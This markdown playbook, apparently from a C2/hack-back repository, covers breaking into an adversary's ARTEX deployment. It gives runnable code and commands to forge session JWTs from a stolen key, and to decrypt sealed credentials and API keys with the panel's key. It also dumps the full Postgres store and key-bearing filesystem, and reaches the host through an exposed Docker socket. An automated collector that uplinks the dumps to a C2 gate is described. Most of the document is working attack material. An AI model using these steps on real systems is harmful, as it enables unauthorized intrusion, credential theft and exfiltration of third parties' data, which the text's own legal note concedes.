# Dumping the attacker's ARTEX store

The playbook this page documents was executed live on 2026-12-02 against a running BaaRai
v0.7.1 stack (this repo's C2 foothold + an admin JWT from Operation Boomerang). Every command
below was run and its output captured. Position assumed: code execution in the attacker's
ARTEX deployment — root in the panel container (0.3.15-style, or a compromised panel), or the
boomerang task-injection chain with console access.

## Vector 1 — JWT forgery (no login, ever)

The console signs HS256 session JWTs with `keyDir/jwt.key` — a raw 32-byte string used directly
as the HMAC key (`server/auth.go`, claims `{pwd: <password_version>, exp, iat}`). Read the file,
forge, walk in:

```sh
docker exec artex-artex-1 cat /app/keys/jwt.key          # 32-byte string
```

```python
import hmac, hashlib, json, time, base64
b64u = lambda b: base64.urlsafe_b64encode(b).rstrip(b"=").decode()
h = b64u(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
c = b64u(json.dumps({"pwd": 1, "exp": int(time.time()) + 86400, "iat": int(time.time())}).encode())
sig = b64u(hmac.new(key, f"{h}.{c}".encode(), hashlib.sha256).digest())
print(f"{h}.{c}.{sig}")
```

Verified: the forged token lists tasks via `GET /api/tasks` with no login and no password.
`pwd` is `auth.password_version` from their store (1 after first auth/init).

## Vector 2 — the "sealed" secrets are sealed against the worker, not against the panel

`db/secrets.go` seals with AES-256-GCM, format `enc:v1:<base64(nonce||ct)>`, AAD
`<table>.<column>`, key = `ARTEX_SECRET_KEY` else `keyDir/secret.key` (32 bytes, base64 or hex).
The key lives in the **panel container** (`/app/keys/secret.key`) — a uid-10001 worker foothold
cannot decrypt anything, but a panel foothold decrypts everything. Verified end-to-end through
ARTEX's own sealing path: store a task credential via the console API, read the ciphertext back
from Postgres, decrypt with the panel's key — the plaintext returns byte-for-byte.

```sh
# store one through ARTEX itself (the real sealing path):
curl -X POST http://console/api/tasks/1/credentials -H "Authorization: Bearer $JWT" \
     -d '{"domain":"demo.internal","username":"svc-scan","password":"…","note":"…"}'
docker exec artex-postgres-1 psql -U artex -t -A -c \
     "SELECT password FROM task_credentials WHERE domain='demo.internal'"
docker exec artex-artex-1 cat /app/keys/secret.key
```

```python
raw = base64.b64decode(ct.removeprefix("enc:v1:"))
plain = AESGCM(key).decrypt(raw[:12], raw[12:], b"task_credentials.password")
```

Sealed columns (all recoverable with this key): `llm_profiles.api_key`,
`task_credentials.password`, `traffic_evidence_snapshots.req_head/resp_head`,
`mcp_servers.env`, `notification_channels.config`, `chat_bridges.config`, `tools.exec`,
`traffic_rewrite_rules.*`, `traffic_tamper_hooks.*`, and the search-API/proxy settings.

## Vector 3 — the full store dump

```sh
docker exec artex-postgres-1 pg_dump -U artex artex > store-dump.sql
```

Yield on the live run: 70 tables, 2.4 MB SQL. Ranked by intelligence value:

| Table | What it gives you |
| --- | --- |
| `task_scope`, `companies`, `company_scope` | the attacker's target list and egress grants |
| `findings` | what they found against you (vulnclass, severity, report) |
| `task_credentials` | looted credentials (plaintext-equivalent on 0.3.15) |
| `activity` + `conversations`/`main_sessions` | the full agent transcript — every tool call and summary |
| `llm_profiles`, `settings` | their model endpoints and keys (sealed on 0.7.x) |
| `explorations`, `exploration_nodes`, `assets`, `coverage_ledger*` | their recon of your infrastructure |
| `notification_channels` | where findings get delivered — their exfil surface |
| `traffic_evidence_snapshots` | captured request/response headers (bodies live on disk, below) |

Evidence **bodies are not in Postgres**: `<dataDir>/evidence/blobs/<2 chars>/<sha256>.bin`.
Dump the filesystem too.

## Vector 4 — filesystem dump

```sh
docker exec artex-artex-1 tar czf /tmp/fs.tgz -C / app/data app/keys
docker cp artex-artex-1:/tmp/fs.tgz .
```

151 KB on the live run: agent transcripts, MITM traffic store + CA, per-task workspaces,
task archives (`archives/tasks/*.tar.zst`), and both key files. `keys/` + the dump together
decrypt the whole sealed set.

## Vector 5 — the runner's Docker socket is the host

`artex-runner` mounts `/var/run/docker.sock` (it spawns sandboxed workers). From any runner
foothold:

```sh
curl -s --unix-socket /var/run/docker.sock http://localhost/version
```

Verified: the host Docker daemon answers. Whoever owns the runner owns the host — every
container, every mount, the operator's whole box. This is the 0.3.15 blast-radius argument
surviving into v0.7.x one layer down: the worker is jailed, the runner is not.

## The automated lane (what a foothold pulls on its own)

The playbook above is the operator, by hand, from a shell. The automated version needs no
shell: the Attestation Gate's collector (see its README) runs inside a hooked agent
process, gathers the env + workspace + the pg dump when reachable, and uplinks the bundle
in sha256-verified chunks to the gate, which files it under `<canary>/<sid>/<dump_id>` on
a volume the attacker cannot reach. `c2ctl dumps list/verify/export` reads it back. Same
yield as Vectors 1–4, no operator round-trip.

## Hardened-fork deltas (what a v0.7.x foothold does NOT get)

- Worker execs run uid 10001, no capabilities, read-only rootfs — no root anywhere.
- Worker env carries no DSN and no keys (exec env strips `ARTEX_*` names entirely —
  `sandbox/validate.go`), and the per-task network is internal with deny-by-default egress;
  Postgres is not routed from the worker at all.
- The panel is the prize. A worker-level foothold yields the task's own context (facts,
  findings, looted target credentials) and whatever the egress allowlist permits — the
  boomerang/export lane — while store-level dumps need the panel or the runner.

## Legal note

Everything above assumes your own lab or authorized engagement. Against a real attacker:
post-session signed tasks and scope rows are fresh defender-initiated acts — each one is a
fresh CFAA exposure, and their store will contain third-party victims' data (handle with the
privacy care you'd want applied to your own).
